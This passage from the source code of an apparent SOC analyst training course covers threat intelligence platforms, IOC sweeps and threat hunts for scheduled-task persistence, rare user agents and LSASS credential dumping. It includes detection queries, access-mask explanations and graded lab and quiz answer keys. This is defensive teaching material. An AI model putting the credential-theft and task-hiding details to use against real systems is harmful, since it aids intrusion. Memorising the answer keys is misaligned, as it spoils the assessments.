<tr><td>Recent enough to still be in use</td><td>Victim data: the victim's own IP addresses, host names or user names</td></tr>
<tr><td></td><td>Free text, descriptions and analyst notes</td></tr>
</table>
<p>Context attributes are still valuable. The legitimate remote-support installer hash tells an analyst what to look for during an investigation, even though alerting on it would fire every time a vendor installs the tool.</p>
<p>Getting indicators out of MISP and into tools is usually done through the REST API. A search for the detection-ready attributes in one event:</p>
<pre class="data">POST /attributes/restSearch
Authorization: &lt;API key&gt;
Content-Type: application/json

{ "returnFormat": "csv", "eventid": 4127, "to_ids": 1 }</pre>

<h4>OpenCTI</h4>
<p><strong>OpenCTI</strong> is an open-source threat intelligence platform built on the STIX 2.1 data model and stored as a knowledge graph. Where MISP grew up around sharing events and indicators, OpenCTI is strongest at linking knowledge: this intrusion set uses these attack patterns, targets this sector, was reported in these reports, and is indicated by these indicators. Things you will see in it:</p>
<ul>
<li><strong>Connectors</strong> that import data (the MITRE ATT&amp;CK dataset, the CISA KEV catalog, MISP instances, TAXII collections, commercial feeds), enrich observables with outside lookups, and stream data out to SIEMs.</li>
<li>A clear split between <strong>observables</strong> (facts such as an IP address that was seen) and <strong>indicators</strong> (detection patterns with a validity period). You can create an indicator from an observable when you decide it is worth detecting, which is the same decision as MISP's to_ids flag.</li>
<li><strong>Reports</strong> as containers: import AA27-063A as a report and attach the intrusion set, its attack patterns and its indicators, so the next analyst sees everything in one graph.</li>
</ul>
<p>Many SOCs run both: MISP to exchange with ISACs and peers, OpenCTI to build and query the knowledge base. CySA+ does not test either product's menus. It tests whether you know what a threat intelligence platform is for: collecting, normalizing, correlating, enriching and distributing intelligence, and feeding detection tools.</p>

<h4>From platform to SIEM: the IOC sweep</h4>
<p>When a new advisory arrives, the first quick check is a <strong>retrospective IOC sweep</strong>: search the logs you already have for the advisory's detection-ready indicators. If a value matches, you have a lead. If nothing matches, you have learned something, but not that you are safe.</p>
<p>In Splunk, export the to_ids attributes to a lookup file and match it against each data source:</p>
<pre class="data">index=proxy earliest=-30d@d
| lookup misp_slag_river value AS dest_domain OUTPUT type AS ioc_type
| lookup misp_slag_river value AS dest_ip OUTPUTNEW type AS ioc_type
| where isnotnull(ioc_type)
| stats count values(dest_domain) AS domains values(action) AS actions BY host user</pre>
<p>Run the same idea against DNS (query and answer fields) and endpoint file events (SHA-256). In Elastic Security, threat intelligence integrations store indicators in <code>logs-ti_*</code> indices, and an <strong>indicator match rule</strong> compares fields such as <code>destination.ip</code> with <code>threat.indicator.ip</code> automatically, including a look-back window.</p>
<p>When the sweep matches, record a sighting in MISP so other analysts (and, if sharing allows, other organizations) know the indicator is live. If an indicator generates nothing but benign matches, record a false-positive sighting and fix its to_ids flag. That is the feedback phase of the intelligence life cycle, done one attribute at a time.</p>
<div class="callout"><strong>Analyst tip:</strong> before you report "no hits," check that you searched the right fields, the right time range and every relevant source. A sweep of proxy logs alone misses hosts that bypass the proxy, such as Plant 2 with its direct internet access. Write down what you did not search.</div>
` },
      lab: {
        title: 'Build the SLAG RIVER event, export STIX, and sweep 30 days in Kestrel Search',
        intro: `<p>Tuesday, 9 March 2027. You are building Kestrel's MISP event for SLAG RIVER in the Threat Intel Platform from two sources: Advisory AA27-048A (event 101, TLP:CLEAR, already in the platform) and an addendum the Manufacturing ISAC sent to members, which arrives when you enable and fetch the MFG-ISAC members feed. Together they hold 18 values: the 13 in event 101 (11 attributes plus the two in its domain-ip object) and the 5 in the addendum. The publishers flagged almost everything for detection; apply the Kestrel MISP standard below to every value yourself.</p>
<p>Then sweep 30 days of Kestrel data (6 February to 7 March 2027, timestamps in UTC) in Kestrel Search with the values you flagged for detection. Three datasets are loaded: the proxy daily summary (<code>index=summary sourcetype=kestrel:proxy:daily</code>, one row per host, destination, user agent and day), the DNS daily summary (<code>index=summary sourcetype=kestrel:dns:daily</code>) and EDR new-executable events (<code>index=edr sourcetype=edr:file</code>, with sha256 and signer).</p>`,
        tools: [{ id: 'intel', scenario: 'w09-advisories', label: 'Open the Threat Intel Platform' }],
        search: { datasets: ['w09-kestrel-proxy-30d', 'w09-kestrel-dns-30d', 'w09-kestrel-edr-file-events-30d'], query: 'index=summary sourcetype=kestrel:proxy:daily | stats count dc(host) AS hosts BY dest_domain dest_ip | sort - hosts', earliest: '02/06/2027:00:00:00', latest: '03/08/2027:00:00:00' },
        steps: [
          { text: 'In the Threat Intel Platform, open Sync Actions, List Feeds, enable the MFG-ISAC members feed and fetch it. Open the addendum (event 103) and note its TLP tag and distribution. Then create the Kestrel SLAG RIVER event: info line, date, threat level, analysis state, and the distribution the standard requires.', min: 7 },
          { text: 'Add all 18 values with Freetext import (copy them from events 101 and 103), correct each type and category, and set the IDS flag on each under the Kestrel MISP standard. Read every warninglist hit before you decide.', min: 14 },
          { text: 'Tag the event with the TLP of its most restricted content and your Admiralty ratings, attach the SLAG RIVER threat-actor cluster and the ATT&CK clusters from event 101, and publish. Open Download as... and compare the STIX 2.1 bundle with the CSV list of IDS attributes (task 5).', min: 8 },
          { text: 'In Kestrel Search, sweep the proxy summary (dest_domain and dest_ip) and the DNS summary (query and answer) with your IDS-flagged domains and IPs. Record each match: host, user, date, time, action.', min: 11 },
          { text: 'Sweep the EDR file events (sha256) with your IDS-flagged hashes. Then measure the noise your IDS-off values would have caused: search the same data for each one that could match a Kestrel field (an address, a hash, a file name or a user agent) and count the rows.', min: 10 },
          { text: 'Back in the Intel Platform, record the sighting for the real match on the right attribute of your event, then answer the graded questions.', min: 6 }
        ],
        data: `<h4>Kestrel MISP standard (excerpt)</h4>
<ul>
<li>Set to_ids ON only for values that are attacker-controlled or attacker-created and specific enough that a match in Kestrel data deserves an analyst's attention.</li>
<li>Set to_ids OFF for: shared hosting or CDN addresses; legitimate software and its hashes; generic file names; user agents that match normal Kestrel browsers; email subjects; Kestrel's own addresses, hosts and accounts; free text.</li>
<li>Kestrel's MISP is connected to the MFG-ISAC community. Any event containing TLP:AMBER or more restricted content uses distribution <em>Your organisation only</em>. An event carries the TLP tag of its most restricted content.</li>
<li>Kestrel's Plant 1 equipment vendors use RemoteDesk Pro under approved exception EXC-031.</li>
</ul>
<h4>Sweep pattern in Kestrel Search</h4>
<pre class="data">index=summary sourcetype=kestrel:proxy:daily
    (dest_domain IN ("&lt;domain 1&gt;", "&lt;domain 2&gt;") OR dest_ip IN ("&lt;ip 1&gt;", "&lt;ip 2&gt;"))
| table date_utc first_seen_utc host user dest_domain dest_ip requests action

index=edr sourcetype=edr:file sha256 IN ("&lt;hash 1&gt;", "&lt;hash 2&gt;")
| stats count BY host file_path signer</pre>`,
        tasks: [
          { q: 'Under the Kestrel MISP standard, how many of the 18 values get to_ids ON?', accept: ['11', 'eleven'], hint: 'Go through the OFF rules one by one: shared address, legitimate software, generic name, normal user agent, subject, Kestrel\'s own address, free text. The warninglist hits help.', explain: 'ON: the four C2, payload and upload IPs (198.51.100.61, 198.51.100.62, 192.0.2.144, 203.0.113.188), the three actor domains, the payload URL, the loader and encryptor hashes, and the sender address: eleven. OFF: 198.51.100.140 (shared hosting), the RemoteDesk hash (legitimate signed installer), setup.exe (generic file name), the Chrome user agent (matches normal Kestrel browsers), the subject line, 203.0.113.5 (Kestrel\'s own egress) and the free-text description.' },
          { q: 'Which MISP attribute type fits billing@vendor-remit.example?', accept: ['email-src'], hint: 'It is the sender of the phishing email.', explain: 'email-src is the type for the sender address of a malicious email (category Payload delivery). email-dst would be the recipient.' },
          { q: 'Which TLP tag does your SLAG RIVER event carry?', accept: ['tlp:amber', 'amber', 'tlp amber'], hint: 'Read the tag on the addendum (event 103). The event carries the TLP of its most restricted content.', explain: 'The advisory is TLP:CLEAR but the ISAC addendum is TLP:AMBER, so the combined event is tlp:amber. You could also split the addendum into its own event, but you may not label the combined event CLEAR.' },
          { q: 'Which MISP distribution level does the event use?', accept: ['your organisation only', 'your organization only', 'organisation only', 'organization only', '0'], hint: 'Read the third bullet of the Kestrel MISP standard.', explain: 'The event contains TLP:AMBER content and Kestrel\'s MISP is connected to the ISAC community, so the standard requires Your organisation only. Otherwise MISP could synchronize AMBER content to every connected member.' },
          { q: 'In your event\'s STIX 2.1 export, which object type represents SLAG RIVER itself?', accept: ['intrusion-set', 'intrusion set'], hint: 'Look for the object whose name is SLAG RIVER. It is not threat-actor.', explain: 'The threat-actor cluster is exported as an intrusion-set: a named group of activity and resources believed to come from one organization, whose real identity is unknown. Each IDS-flagged attribute becomes an indicator with an "indicates" relationship to it; the IDS-off values become observables or notes that carry no detection pattern.' },
          { q: 'Which Kestrel host matched an IDS-flagged value in the sweep?', accept: ['kst-lt-0316', 'kst-lt-0316.corp.kestrelmfg.example'], hint: 'Sweep dest_domain and dest_ip in the proxy summary, query and answer in DNS, sha256 in EDR.', explain: 'One host, KST-LT-0316 (10.30.1.26, user ptorres, Plant 1): one proxy row and one DNS row for docs-share-review.test (198.51.100.62) on 2027-02-19 at 20:37:12 UTC (14:37 CST). No EDR file event matches the loader or encryptor hashes. This is the same match as Monday\'s KST-9102.' },
          { q: 'Was that proxy request allowed or blocked?', accept: ['blocked'], hint: 'Read the action field of the matching proxy row.', explain: 'Blocked, with 1 request and 1,830 bytes in, which is consistent with a block page. With no matching file event and no other SLAG RIVER traffic, this is a near miss: ptorres clicked the link. Confirm the email in the gateway logs, purge it from every mailbox and talk to the user.' },
          { q: 'How many proxy rows have dest_ip 198.51.100.140, the shared hosting address you set to to_ids OFF?', accept: ['750'], hint: 'index=summary sourcetype=kestrel:proxy:daily dest_ip=198.51.100.140 | stats count', explain: '750 rows from 93 hosts, all to legitimate sites (pumpparts-supplier.example and fonts.webcdn.example) hosted on that shared address. Alerting on it would have buried the one real match, as Monday\'s KST-9101 showed.' },
          { q: 'How many EDR file events match the RemoteDesk installer hash?', accept: ['4', 'four'], hint: 'Search sha256 in index=edr sourcetype=edr:file.', explain: 'Four Plant 1 laptops installed the legitimate RemoteDesk Pro installer under exception EXC-031 (Monday\'s KST-9105). All four are benign, which is why the hash is context (to_ids OFF) and not an alerting indicator.' },
          { q: 'Which MISP sighting type number do you record for the match your sweep found?', accept: ['0', 'type 0', 'sighting', 'sighting type 0'], hint: 'MISP has three sighting types, numbered 0 to 2. The lesson section on sightings says which one records that a value was really seen.', explain: 'Type 0, a sighting: the indicator was genuinely seen in Kestrel data. A false-positive sighting (type 1) is for a benign match, such as the shared hosting IP if someone had flagged it for detection.' }
        ]
      },
      check: { questions: [
        { q: 'An actor learns that defenders are detecting its malware by file hash. Which change costs the actor the LEAST effort?', options: ['Rewriting its credential-dumping method', 'Recompiling the malware so the hash changes', 'Training operators on a new lateral movement technique', 'Replacing its C2 framework with a new tool'], answer: 1, explain: 'Hash values sit at the bottom of the Pyramid of Pain: one changed byte gives a new hash. Changing techniques or tools is far more expensive for the attacker.' },
        { q: 'Which detection gives Kestrel the MOST durable value against COPPER FOUNDRY?', options: ['Blocking the five IP addresses listed in the advisory at the perimeter firewall', 'Alerting on the SHA-256 of wdsync.exe in EDR file creation events', 'Alerting when rundll32.exe opens LSASS with comsvcs.dll in the call trace', 'Blocking update-cdn-sync.test and its subdomains at the web proxy'], answer: 2, explain: 'The rundll32 and comsvcs.dll behavior is a TTP, at the top of the Pyramid of Pain. IPs, hashes and domains are all easy for the actor to change.' },
        { q: 'In STIX 2.1, which object type records that a specific indicator was observed at a specific organization, and how many times?', options: ['relationship', 'observed-data', 'sighting', 'report'], answer: 2, explain: 'A sighting is a STIX Relationship Object that says an indicator (or other object) was seen, where and how many times. observed-data holds raw facts but does not by itself say "this indicator was seen here."' },
        { q: 'A partner wants to receive new STIX indicators from Kestrel\'s intelligence platform automatically every hour over HTTPS. Which standard defines that transport?', options: ['TAXII', 'TLP', 'Sigma', 'YARA'], answer: 0, explain: 'TAXII defines how STIX content is exchanged over HTTPS, using API roots and collections. TLP is a sharing label, Sigma is a detection rule format, and YARA matches file content.' },
        { q: 'An analyst adds a value to a MISP event and MISP shows a warning that it matches a warninglist of public DNS resolvers. What should the analyst do?', options: ['Set to_ids ON so the SIEM alerts on it', 'Keep it as context with to_ids OFF, or remove it', 'Change the event TLP to RED so it is not shared', 'Delete the whole event and report the feed as noisy'], answer: 1, explain: 'Warninglists exist to catch values that would cause floods of false positives. A public DNS resolver should not be an alerting indicator. Keep it as context if it helps explain the report.' },
        { q: 'An advisory lists the SHA-256 of a legitimate, signed remote-support installer that the actor installed on victims. Kestrel\'s plant vendors use the same tool. How should the analyst store this value in MISP?', options: ['to_ids ON with category Payload installation', 'to_ids OFF, kept as context with a comment', 'Not at all; legitimate files never belong in MISP', 'to_ids ON with a false-positive sighting'], answer: 1, explain: 'A match on a legitimate tool used by Kestrel\'s own vendors would alert on approved activity. Keeping it as context lets an investigator recognize it during an incident without generating alerts.' },
        { q: 'Kestrel\'s hunters want to link their COPPER FOUNDRY event in MISP to the ATT&CK technique T1053.005 so it correlates with other organizations\' reporting. What should they attach?', options: ['A galaxy cluster from the MITRE ATT&CK attack-pattern galaxy', 'A tlp:green tag that names the technique in its value', 'A text attribute containing "T1053.005"', 'A sighting of type 2 recorded against the technique ID'], answer: 0, explain: 'Galaxies hold shared knowledge bases such as ATT&CK. Attaching the attack-pattern cluster links the event to a standard technique entry that other MISP users also use.' },
        { q: 'In STIX 2.1, how is a named threat group whose real-world identity is unknown, such as COPPER FOUNDRY, usually modeled?', options: ['As an identity object', 'As an intrusion-set object', 'As a campaign object', 'As a vulnerability object'], answer: 1, explain: 'An intrusion-set groups behaviors and resources believed to come from one organization, which is how most named groups are represented. A campaign is a time-bounded set of activity, and identity describes organizations or individuals such as victims and sources.' },
        { q: 'An IOC sweep across 30 days of proxy logs finds no matches for an advisory\'s indicators. Which conclusion is BEST supported?', options: ['Kestrel was not targeted by the actor while the indicators were active, so the advisory can be closed without further work','The advisory is inaccurate, because a real campaign against the sector would have matched', 'No proxy traffic matched those values in that period; other sources and the actor\'s TTPs still need checking', 'The indicators should be deleted from MISP, because they produced no value in the sweep'], answer: 2, explain: 'A clean sweep only proves what it searched. Hosts may bypass the proxy, the actor may use new infrastructure, and other data sources may hold traces. TTP hunting is the next step.' },
        { q: 'Which statement BEST describes the difference between observables and indicators in OpenCTI?', options: ['Observables are always malicious and are sent to the SIEM; indicators are always benign context that analysts keep for reference', 'Observables record facts that were seen; indicators are detection patterns, with a validity period, that analysts chose to detect on', 'Indicators are imported only from MISP and observables only from TAXII collections, so the difference is where the data came from', 'They are two names for the same object; OpenCTI keeps both only for compatibility with STIX 2.0 and STIX 2.1 bundles'], answer: 1, explain: 'OpenCTI separates what was observed (an IP address) from the decision to detect on it (an indicator with a pattern and valid_from and valid_until). That decision is the same judgment as MISP\'s to_ids flag.' }
      ] },
      submit: {
        prompt: 'Write the change note you would attach to the SLAG RIVER MISP event for the rest of the SOC. Explain the event\'s TLP and distribution settings and why. List the to_ids OFF values in groups and give the reason for each group. Report the sweep result: what matched, where, when, whether it was allowed or blocked, and what you recommend for the matching host and for the phishing email. Finish with the noise you measured from the to_ids OFF values and one sentence on what it would have cost Tier 1 if those values had been sent to the SIEM as alerts.',
        minWords: 200,
        rubric: [
          'TLP and distribution are correct and justified from the sources\' markings',
          'to_ids OFF values are grouped with correct reasons',
          'Sweep result is precise: host, user, time with time zone, action, and what was not found',
          'Recommendations for the near miss are concrete and proportionate',
          'Noise is quantified with numbers from the data'
        ]
      }
    },
    {
      n: 3,
      title: 'Threat hunting',
      learn: { html: `
<p>Every detection the SOC owns was written by someone who imagined an attack in advance. Attackers who do something nobody imagined, or who do it quietly enough to stay under a threshold, produce no alert at all. Those are the false negatives from week 1, and <strong>threat hunting</strong> is how a SOC finds them. A hunt is a proactive, human-led search through your own data for threats that have evaded existing detections. It starts from the assumption that something is already wrong, then tries to prove or disprove it.</p>

<h4>Hunting is not triage and not incident response</h4>
<table>
<tr><th></th><th>Alert triage</th><th>Threat hunting</th><th>Incident response</th></tr>
<tr><td>Starts from</td><td>An alert</td><td>A hypothesis</td><td>A confirmed incident</td></tr>
<tr><td>Question</td><td>Is this alert real?</td><td>Is this behavior happening here, undetected?</td><td>How far did it spread and how do we remove it?</td></tr>
<tr><td>Success looks like</td><td>A correct disposition</td><td>A finding, or a confident "not here," plus a new detection or a documented visibility gap</td><td>Containment, eradication, recovery</td></tr>
</table>
<p>A hunt that finds an intrusion becomes an incident and moves to IR. A hunt that finds nothing still pays off if it produces a detection, a baseline, or a list of data you discovered you do not have.</p>

<h4>Three ways to start a hunt</h4>
<table>
<tr><th>Type</th><th>Trigger</th><th>Kestrel example</th></tr>
<tr><td><strong>Hypothesis-driven</strong></td><td>Knowledge of attacker behavior, usually an ATT&amp;CK technique, plus knowledge of your environment</td><td>"Attackers who reach engineering workstations will want credentials. If someone has dumped LSASS on an engineering workstation in the past 30 days, Sysmon event 10 will show a non-security process opening lsass.exe with read access."</td></tr>
<tr><td><strong>Intel-driven</strong></td><td>A specific report, advisory or ISAC post about an actor</td><td>"AA27-063A says COPPER FOUNDRY persists with scheduled tasks under fake \\Microsoft\\Windows\\ folders. Do we have any?"</td></tr>
<tr><td><strong>Analytics-driven</strong></td><td>Statistics, anomaly detection, machine learning or user and entity behavior analytics (UEBA) that point at something unusual</td><td>"A model flags KST-ENG-WS-022 for an unusual volume of uploads compared with its peer group. Investigate why."</td></tr>
</table>
<p>In practice the types blend. An intel-driven hunt still needs a written hypothesis, and an analytics-driven lead still needs a human to decide what it means. Some teams add a fourth type, <strong>situational or entity-driven</strong> hunting, which focuses on the crown jewels: "If someone were after our pump designs, where would they go, and what would it look like there?"</p>

<h4>Writing a hypothesis that can be tested</h4>
<p>A good hypothesis names the behavior, the place, the data that would show it and the time range. Compare:</p>
<ul>
<li>Weak: "Let's look for bad stuff on the servers."</li>
<li>Weak: "There might be credential dumping."</li>
<li>Strong: "An adversary has created scheduled tasks for persistence (T1053.005) on Kestrel workstations outside Engineering. If so, the task inventory collected on 9 March will contain tasks that are rare across the fleet, launch binaries from user-writable folders, or were registered by user accounts in the last 60 days."</li>
</ul>
<p>The strong version tells you exactly what data to pull, what to look for in it, and when you are finished. It can also be proven false, which matters: a hypothesis that cannot fail cannot teach you anything.</p>

<h4>The hunting loop</h4>
<p>Hunting is a cycle, not a one-off project. One widely used model has four steps:</p>
<ol>
<li><strong>Create a hypothesis</strong> from intelligence, ATT&amp;CK, past incidents or analytics.</li>
<li><strong>Investigate</strong> with tools and techniques: searches, stacking, visualizations, pivots between data sources.</li>
<li><strong>Uncover new patterns and TTPs</strong>: a finding, or a confident negative, plus what you learned about normal behavior in your environment.</li>
<li><strong>Inform and enrich analytics</strong>: turn what you learned into detections, baselines, enrichment and better data collection. The next loop starts from a stronger position.</li>
</ol>
<p>A newer framework, PEAK (Prepare, Execute, Act with Knowledge), describes the same flow with more emphasis on preparation and on writing up results. Whatever the model, the steps you must not skip are the first (a real hypothesis) and the last (feeding the results back into detection).</p>

<h4>How mature is the hunting program?</h4>
<p>The Hunting Maturity Model (HMM), published by Sqrrl, describes how far an organization's hunting has developed, from level 0 to level 4:</p>
<table>
<tr><th>Level</th><th>Name</th><th>What it looks like</th></tr>
<tr><td>HMM0</td><td>Initial</td><td>Relies on automated alerts only; collects little data beyond what the alerting tools need.</td></tr>
<tr><td>HMM1</td><td>Minimal</td><td>Searches collected data for indicators from threat intelligence; collects a moderate or high amount of data.</td></tr>
<tr><td>HMM2</td><td>Procedural</td><td>Follows hunting procedures written by others, such as published hunts for common techniques, on a regular schedule.</td></tr>
<tr><td>HMM3</td><td>Innovative</td><td>Creates its own hunting procedures based on its environment and threats.</td></tr>
<tr><td>HMM4</td><td>Leading</td><td>Turns most successful hunts into automated detection, so hunters keep moving on to new questions.</td></tr>
</table>
<p>Tuesday's IOC sweep was HMM1 work. Today's guided hunts are HMM2. The goal for Kestrel's SOC by the end of the year is HMM3: hunts designed around Kestrel's own crown jewels and threat profile, with every successful hunt ending in a detection.</p>

<h4>Check your data before you hunt</h4>
<p>A hunt can only find what your telemetry records. Before running a query, list the data sources that would show the behavior and confirm you actually collect them, for the hosts in scope, for the whole time range. At Kestrel, Sysmon runs only on servers and engineering workstations, so an LSASS hunt on finance laptops would need EDR data instead. Plant 2 has no DNS logging and bypasses the proxy, so a network hunt there needs firewall logs. A hunt that quietly skips half the environment and reports "nothing found" is worse than no hunt, because people will believe it.</p>

<h4>Baselines: knowing what normal looks like</h4>
<p>You cannot spot abnormal without knowing normal. A <strong>baseline</strong> is a description of expected behavior for a set of systems or users: which scheduled tasks exist on a standard workstation, which processes normally touch LSASS, which user agents the proxy usually sees, which hours a service account logs on. Sources for a baseline include:</p>
<ul>
<li>The <strong>gold image</strong>: what is on a freshly built Kestrel laptop or server before anyone uses it.</li>
<li>Software inventory and approved exceptions: what IT has deployed on purpose.</li>
<li>The data itself: what has been true across the fleet for the last 30 or 90 days.</li>
</ul>
<p>Baselines go stale. Software updates add tasks; new tools add user agents. Rebuild them on a schedule, and record the date of the baseline you used in every hunt.</p>

<h4>Stacking and long-tail analysis</h4>
<p>The most useful hunting technique you will learn this week is also the simplest. <strong>Stacking</strong> (frequency analysis) means counting how often each value of a field occurs across many systems, then sorting by the count. Common values form the "head" of the distribution: things on every machine, almost always legitimate. Rare values form the <strong>long tail</strong>. Attacker artifacts usually live in the tail, because an intrusion touches a handful of systems while legitimate software is deployed everywhere.</p>
<p>Rules for stacking well:</p>
<ul>
<li><strong>Count hosts, not events.</strong> A noisy legitimate program on one server can produce thousands of events. "Seen on how many hosts" is usually the better measure of rarity.</li>
<li><strong>Stack on the right combination of fields.</strong> A scheduled task name alone may be common, but the same name with a different command line on one host is exactly what you want to find.</li>
<li><strong>Normalize first.</strong> Strip values that are unique by design, such as user SIDs in task names, GUIDs in folder paths, version numbers in user agents, before counting. Otherwise everything looks rare.</li>
<li><strong>Rare is not the same as malicious.</strong> The tail also holds the one engineer with a niche license tool and the IT admin's test script. Every tail item needs a short investigation and a recorded verdict.</li>
<li><strong>Set a cut-off and stick to it.</strong> For example, review every value seen on fewer than 5 hosts. Write the cut-off in the hunt record.</li>
</ul>
<p>In Splunk:</p>
<pre class="data">index=proxy earliest=-30d@d
| stats dc(host) AS hosts sum(requests) AS requests values(dest_domain) AS domains BY user_agent
| sort hosts
| head 15</pre>
<p>In Elastic with ES|QL:</p>
<pre class="data">FROM logs-windows.sysmon_operational-*
| WHERE event.code == "10" AND winlog.event_data.TargetImage LIKE "*lsass.exe"
| STATS events = COUNT(*), hosts = COUNT_DISTINCT(host.name) BY winlog.event_data.SourceImage, winlog.event_data.GrantedAccess
| SORT events ASC</pre>
<p>Without a SIEM, a spreadsheet pivot table does the same job: rows = the field you are stacking, values = distinct count of host. In today's lab you stack in Kestrel Search, and an inventory loaded as a lookup is stacked the same way: <code>| inputlookup d3_schtasks_inventory_2027_03_09 | stats dc(host) AS hosts BY task | sort hosts</code>.</p>

<h4>Hunt 1: scheduled tasks</h4>
<p>Scheduled tasks (T1053.005) are one of the most common persistence methods on Windows because they are built in, run reliably, and can run as SYSTEM. Where to look:</p>
<ul>
<li><strong>Task Scheduler Operational log</strong> (Microsoft-Windows-TaskScheduler/Operational): event 106 task registered, 140 task updated, 141 task deleted, 200 action started, 201 action completed.</li>
<li><strong>Security log</strong>, if "Audit Other Object Access Events" is enabled: 4698 task created, 4699 deleted, 4700 enabled, 4701 disabled, 4702 updated. Event 4698 includes the full task XML.</li>
<li><strong>On disk and in the registry:</strong> task XML files under <code>C:\\Windows\\System32\\Tasks</code>, and the TaskCache keys under <code>HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache</code>.</li>
<li><strong>Inventory:</strong> <code>schtasks /query /fo CSV /v</code> or <code>Get-ScheduledTask</code> on one host; an EDR query or a Velociraptor artifact such as Windows.System.TaskScheduler across the fleet.</li>
</ul>
<p>Event logs show changes during their retention period. An inventory shows what exists right now, including tasks created long ago. Use both. What makes a task suspicious:</p>
<ul>
<li>It is rare across the fleet and not in the gold image or software inventory.</li>
<li>The action runs from a user-writable folder (<code>C:\\Users\\Public</code>, <code>C:\\ProgramData</code>, <code>AppData</code>, <code>Temp</code>) or runs a script host or LOLBin (powershell.exe, cmd.exe, rundll32.exe, mshta.exe) with encoded or hidden arguments.</li>
<li>A Windows-looking name or path that does not exist on a clean build, or a system binary name (svchost.exe) in the wrong folder. Imitating legitimate names is T1036.004 and T1036.005.</li>
<li>It was registered recently, or at an odd hour, or by a user account rather than an installer or SYSTEM.</li>
<li>It is missing from <code>schtasks</code> output but present in the registry. Some actors delete the task's security descriptor (the SD value in the TaskCache Tree key) to hide it from normal queries.</li>
</ul>

<h4>Hunt 2: rare user agents</h4>
<p>The user-agent header is a string a client sends with every HTTP request to say what software it is. Browsers send long, standard strings; tools and malware often send something different: a scripting library (<code>python-requests</code>, <code>curl</code>, <code>Go-http-client</code>), an empty string, a typo, or a browser version so old no real user runs it. You find user agents in proxy logs, web server logs and Zeek's <code>http.log</code>:</p>
<pre class="data">zeek-cut user_agent &lt; http.log | sort | uniq -c | sort -n | head -15</pre>
<p>Stack user agents by number of distinct hosts and read the bottom of the list. For each rare one, pivot: which host, which user, which destinations, at what times, how many requests? A user agent seen on one host, talking to one destination, around the clock, with steady request counts, deserves a close look. Two cautions. Legitimate scripts and admin tools also produce rare user agents, so check with the owners and record the answer. And careful actors copy a current browser string (COPPER FOUNDRY does), which puts their traffic in the head of the stack. For them you need other features: SYSTEM or machine-account traffic where a person should be browsing, perfectly regular timing, or destinations nobody else visits.</p>

<h4>Hunt 3: LSASS access through Sysmon event 10</h4>
<p>The Local Security Authority Subsystem Service (lsass.exe) holds credential material for logged-on users. Reading its memory is the classic way to steal credentials (T1003.001). Sysmon <strong>event ID 10 (ProcessAccess)</strong> records when one process opens a handle to another. Because it is noisy, most Sysmon configurations only log it for sensitive targets such as lsass.exe. Key fields:</p>
<table>
<tr><th>Field</th><th>Meaning</th></tr>
<tr><td>SourceImage, SourceProcessId, SourceUser</td><td>The process that asked for access, and who it ran as</td></tr>
<tr><td>TargetImage</td><td>The process being opened (here, C:\\Windows\\system32\\lsass.exe)</td></tr>
<tr><td>GrantedAccess</td><td>The access rights granted, as a hexadecimal bitmask</td></tr>
<tr><td>CallTrace</td><td>The chain of DLLs and offsets that led to the open call. comsvcs.dll, dbghelp.dll or dbgcore.dll here suggest a memory dump; UNKNOWN entries suggest code running from memory that is not backed by a file on disk.</td></tr>
</table>
<p>To read GrantedAccess, add up the rights in it:</p>
<table>
<tr><th>Right</th><th>Value</th><th>Lets the caller...</th></tr>
<tr><td>PROCESS_QUERY_LIMITED_INFORMATION</td><td>0x1000</td><td>Read basic information such as the image name</td></tr>
<tr><td>PROCESS_QUERY_INFORMATION</td><td>0x0400</td><td>Read more process information, such as the token</td></tr>
<tr><td>PROCESS_VM_READ</td><td>0x0010</td><td>Read the process's memory</td></tr>
<tr><td>PROCESS_VM_WRITE</td><td>0x0020</td><td>Write to the process's memory</td></tr>
<tr><td>PROCESS_VM_OPERATION</td><td>0x0008</td><td>Change memory protections and allocations</td></tr>
<tr><td>PROCESS_CREATE_THREAD</td><td>0x0002</td><td>Start a thread inside the process</td></tr>
<tr><td>PROCESS_ALL_ACCESS</td><td>0x1FFFFF</td><td>Everything</td></tr>
</table>
<p>So 0x1000 is query only. 0x1400 is both query rights, still no memory read. 0x1010 is query limited plus VM_READ, and 0x1410 adds query information: both can read LSASS memory, which is what credential theft needs, and both are widely associated with credential-dumping tools. 0x1FFFFF is full access, which dump utilities often request. But security products also read LSASS memory to protect it, so a mask alone is not a verdict. The hunt method is: stack by SourceImage and GrantedAccess together, compare each pair with your baseline of approved readers (full path, not just file name), and investigate every pair that is not on the list.</p>
<p>When you find one, pivot. Sysmon event 1 gives the source process's command line and parent. Event 11 shows whether a dump file was written. The logon events on that host show who was logged on, and therefore whose credentials are now at risk.</p>
<div class="callout"><strong>Exam tip:</strong> know which logs answer which hunt. Persistence through tasks: Task Scheduler 106 or Security 4698. Credential access against LSASS: Sysmon event 10. Unusual web clients: proxy logs or Zeek http.log. If a question asks how to find activity "on hosts where no alert fired," the answer is a hunt, usually built on stacking.</div>
` },
      lab: {
        title: 'Three guided hunts in Kestrel Search, recorded in ATT&CK',
        intro: `<p>Wednesday, 10 March 2027. Marcus Chen has assigned you three practice hunts on data the SOC already holds, so you can learn the method before Thursday. Work each one in Kestrel Search: hypothesis, data, stack, tail review, verdict. Every rare item gets a written verdict, even when it is benign. Then record the hunts as a coverage layer in the ATT&amp;CK Navigator. All timestamps are UTC.</p>
<ul>
<li><strong>Hunt 1 data:</strong> the scheduled task inventory of the 63 Windows workstations and laptops outside Engineering, collected 9 March, loaded as a lookup: <code>| inputlookup d3_schtasks_inventory_2027_03_09</code> (fields host, task, command, run_as, author, registered). Engineering and the servers are collected separately.</li>
<li><strong>Hunt 2 data:</strong> the 30-day proxy summary you swept yesterday: <code>index=summary sourcetype=kestrel:proxy:daily</code>.</li>
<li><strong>Hunt 3 data:</strong> every Sysmon event 10 against lsass.exe from the 42 servers and Engineering workstations between 25 January and 7 February 2027: <code>index=wineventlog source="w09-d3-sysmon10-lsass-2027-01-25-to-02-07.csv"</code>.</li>
</ul>`,
        search: { datasets: ['w09-d3-schtasks-inventory-2027-03-09', 'w09-kestrel-proxy-30d', 'w09-d3-sysmon10-lsass-2027-01-25-to-02-07'], query: '| inputlookup d3_schtasks_inventory_2027_03_09 | stats count BY host | stats count AS hosts', earliest: '01/25/2027:00:00:00', latest: '03/08/2027:00:00:00' },
        tools: [{ id: 'attack', scenario: 'w09-advisories', label: 'Record hunt coverage in the ATT&CK Navigator' }],
        steps: [
